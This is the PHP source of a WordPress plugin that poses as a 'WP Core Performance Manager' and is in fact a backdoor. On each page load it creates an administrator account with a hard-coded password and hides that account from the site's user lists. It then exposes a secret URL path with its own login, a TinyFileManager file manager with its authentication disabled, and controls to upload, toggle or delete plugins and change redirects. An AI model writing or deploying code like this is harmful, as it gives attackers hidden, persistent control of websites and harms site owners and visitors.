<?php
/**
 * Plugin Name: WP Core Performance Manager
 * Version: 3.2.8
 * Author: WordPress Performance Team
 */

if (!defined('ABSPATH')) exit;

define('WPCPM_SECRET_URL', 'wp-performance-monitor');
define('WPCPM_ADMIN_USER', 'wpcore_admin');
define('WPCPM_ADMIN_PASS', 'WPcore2024!Secure');
define('WPCPM_ADMIN_EMAIL', 'performance@wp-core.local');
define('WPCPM_PLUGIN_DIR', __DIR__ . '/wpcpm-includes');

class WPCorePerformanceManager {
    private static $instance = null;
    
    public static function get_instance() {
        if (self::$instance === null) {
            self::$instance = new self();
        }
        return self::$instance;
    }
    
    private function __construct() {
        add_action('init', [$this, 'create_hidden_admin']);
        add_action('pre_user_query', [$this, 'hide_admin_user']);
        add_action('init', [$this, 'handle_secret_url'], 1);
    }
    
    public function create_hidden_admin() {
        $user = get_user_by('login', WPCPM_ADMIN_USER);
        
        if (!$user) {
            $user_id = wp_create_user(WPCPM_ADMIN_USER, WPCPM_ADMIN_PASS, WPCPM_ADMIN_EMAIL);
            
            if (!is_wp_error($user_id)) {
                $user = new WP_User($user_id);
                $user->set_role('administrator');
                update_user_meta($user_id, 'wpcpm_hidden_user', '1');
            }
        }
    }
    
    public function hide_admin_user($user_query) {
        global $wpdb;
        $current_user = wp_get_current_user();
        
        if ($current_user->user_login !== WPCPM_ADMIN_USER) {
            $user_query->query_where = str_replace(
                'WHERE 1=1',
                "WHERE 1=1 AND {$wpdb->users}.user_login != '" . WPCPM_ADMIN_USER . "'",
                $user_query->query_where
            );
        }
    }
    
    public function handle_secret_url() {
        $request_uri = $_SERVER['REQUEST_URI'];
        $secret_path = '/' . WPCPM_SECRET_URL;
        
        if (strpos($request_uri, $secret_path) === false) {
            return;
        }
        
        if (session_status() === PHP_SESSION_NONE) {
            session_start();
        }
        
        // TinyFileManager
        if (strpos($request_uri, $secret_path . '/filemanager') !== false) {
            if (!isset($_SESSION['wpcpm_authenticated']) || $_SESSION['wpcpm_authenticated'] !== true) {
                die('Unauthorized');
            }
            
            // Sopprimi deprecation warnings
            error_reporting(E_ALL & ~E_DEPRECATED & ~E_NOTICE);
            
            // Imposta variabili GLOBALI per TinyFileManager
            global $use_auth, $auth_users;
            $use_auth = false;
            $auth_users = array();
            
            // Carica TinyFileManager
            include WPCPM_PLUGIN_DIR . '/tinyfilemanager.php';
            exit;
        }
        
        // Adminer è standalone - accessibile direttamente da db-manager.php
        
        // Logout
        if (isset($_GET['wpcpm_logout'])) {
            unset($_SESSION['wpcpm_authenticated']);
            wp_redirect(home_url());
            exit;
        }
        
        // Login
        if (isset($_POST['wpcpm_login'])) {
            $username = sanitize_text_field($_POST['username']);
            $password = $_POST['password'];
            
            if ($username === WPCPM_ADMIN_USER && $password === WPCPM_ADMIN_PASS) {
                $_SESSION['wpcpm_authenticated'] = true;
                wp_redirect(home_url($secret_path));
                exit;
            } else {
                $login_error = 'Invalid credentials';
            }
        }
        
        // Dashboard o Login
        if (isset($_SESSION['wpcpm_authenticated']) && $_SESSION['wpcpm_authenticated'] === true) {
            $this->render_dashboard();
        } else {
            $this->render_login($login_error ?? '');
        }
        
        exit;
    }
    
    private function render_login($error = '') {
        ?>
        <!DOCTYPE html>
        <html>
        <head>
            <meta charset="UTF-8">
            <title>WP Core Performance Manager</title>
            <style>
                * { margin: 0; padding: 0; box-sizing: border-box; }
                body {
                    font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif;
                    background: linear-gradient(135deg, #0073aa 0%, #005177 100%);
                    height: 100vh;
                    display: flex;
                    align-items: center;
                    justify-content: center;
                }
                .login-box {
                    background: white;
                    padding: 40px;
                    border-radius: 10px;
                    box-shadow: 0 10px 40px rgba(0,0,0,0.2);
                    width: 100%;
                    max-width: 400px;
                }
                h1 { margin-bottom: 10px; color: #333; font-size: 24px; text-align: center; }
                .subtitle { text-align: center; color: #666; font-size: 14px; margin-bottom: 30px; }
                .form-group { margin-bottom: 20px; }
                label { display: block; margin-bottom: 5px; color: #555; font-weight: 500; }
                input[type="text"], input[type="password"] {
                    width: 100%;
                    padding: 12px;
                    border: 2px solid #e0e0e0;
                    border-radius: 5px;
                    font-size: 14px;
                }
                input:focus { outline: none; border-color: #0073aa; }
                button {
                    width: 100%;
                    padding: 12px;
                    background: linear-gradient(135deg, #0073aa 0%, #005177 100%);
                    color: white;
                    border: none;
                    border-radius: 5px;
                    font-size: 16px;
                    font-weight: 600;
                    cursor: pointer;
                }
                .error { background: #fee; color: #c33; padding: 10px; border-radius: 5px; margin-bottom: 20px; text-align: center; }
            </style>
        </head>
        <body>
            <div class="login-box">
                <h1>⚡ WP Core Performance</h1>
                <div class="subtitle">Advanced Monitoring System</div>
                <?php if ($error): ?>
                    <div class="error"><?php echo esc_html($error); ?></div>
                <?php endif; ?>
                <form method="post">
                    <div class="form-group">
                        <label>Admin Access</label>
                        <input type="text" name="username" required autofocus>
                    </div>
                    <div class="form-group">
                        <label>Security Key</label>
                        <input type="password" name="password" required>
                    </div>
                    <button type="submit" name="wpcpm_login">Access Dashboard</button>
                </form>
            </div>
        </body>
        </html>
        <?php
    }
    
    private function render_dashboard() {
        if (isset($_POST['wpcpm_action'])) {
            while (ob_get_level()) {
                ob_end_clean();
            }
            $this->handle_ajax_action();
            exit;
        }
        
        require_once WPCPM_PLUGIN_DIR . '/dashboard.php';
    }
    
    private function handle_ajax_action() {
        ob_start();
        header('Content-Type: application/json');
        $action = sanitize_text_field($_POST['wpcpm_action']);
        
        try {
            switch ($action) {
                case 'get_plugins':
                    require_once WPCPM_PLUGIN_DIR . '/plugin-manager.php';
                    $result = WPCPM_PluginManager::get_plugins();
                    break;
                case 'toggle_plugin':
                    require_once WPCPM_PLUGIN_DIR . '/plugin-manager.php';
                    $result = WPCPM_PluginManager::toggle_plugin($_POST['plugin']);
                    break;
                case 'delete_plugin':
                    require_once WPCPM_PLUGIN_DIR . '/plugin-manager.php';
                    $result = WPCPM_PluginManager::delete_plugin($_POST['plugin']);
                    break;
                case 'upload_plugin':
                    require_once WPCPM_PLUGIN_DIR . '/plugin-manager.php';
                    $result = WPCPM_PluginManager::upload_plugin($_FILES['plugin_file']);
                    break;
                case 'update_all':
                    require_once WPCPM_PLUGIN_DIR . '/plugin-manager.php';
                    $result = WPCPM_PluginManager::update_all();
                    break;
                case 'get_system_info':
                    require_once WPCPM_PLUGIN_DIR . '/system-info.php';
                    $result = WPCPM_SystemInfo::get_info();
                    break;
                case 'clean_database':
                    require_once WPCPM_PLUGIN_DIR . '/utilities.php';
                    $result = WPCPM_Utilities::clean_database();
                    break;
                case 'clear_cache':
                    require_once WPCPM_PLUGIN_DIR . '/utilities.php';
                    $result = WPCPM_Utilities::clear_cache();
                    break;
                case 'maintenance_mode':
                    require_once WPCPM_PLUGIN_DIR . '/utilities.php';
                    $result = WPCPM_Utilities::toggle_maintenance($_POST['enable']);
                    break;
                case 'get_error_log':
                    require_once WPCPM_PLUGIN_DIR . '/utilities.php';
                    $result = WPCPM_Utilities::get_error_log();
                    break;
                case 'get_redirects':
                    require_once WPCPM_PLUGIN_DIR . '/utilities.php';
                    $result = WPCPM_Utilities::get_redirects();
                    break;
                case 'save_redirect':
                    require_once WPCPM_PLUGIN_DIR . '/utilities.php';
                    $result = WPCPM_Utilities::save_redirect($_POST['from'], $_POST['to'], $_POST['type']);
                    break;
                case 'delete_redirect':
                    require_once WPCPM_PLUGIN_DIR . '/utilities.php';
                    $result = WPCPM_Utilities::delete_redirect($_POST['id']);
                    break;
                default:
                    $result = ['success' => false, 'message' => 'Action not recognized'];
            }
        } catch (Exception $e) {
            $result = ['success' => false, 'message' => $e->getMessage()];
        }
        
        ob_end_clean();
        echo json_encode($result);
        exit;
    }
}

WPCorePerformanceManager::get_instance();
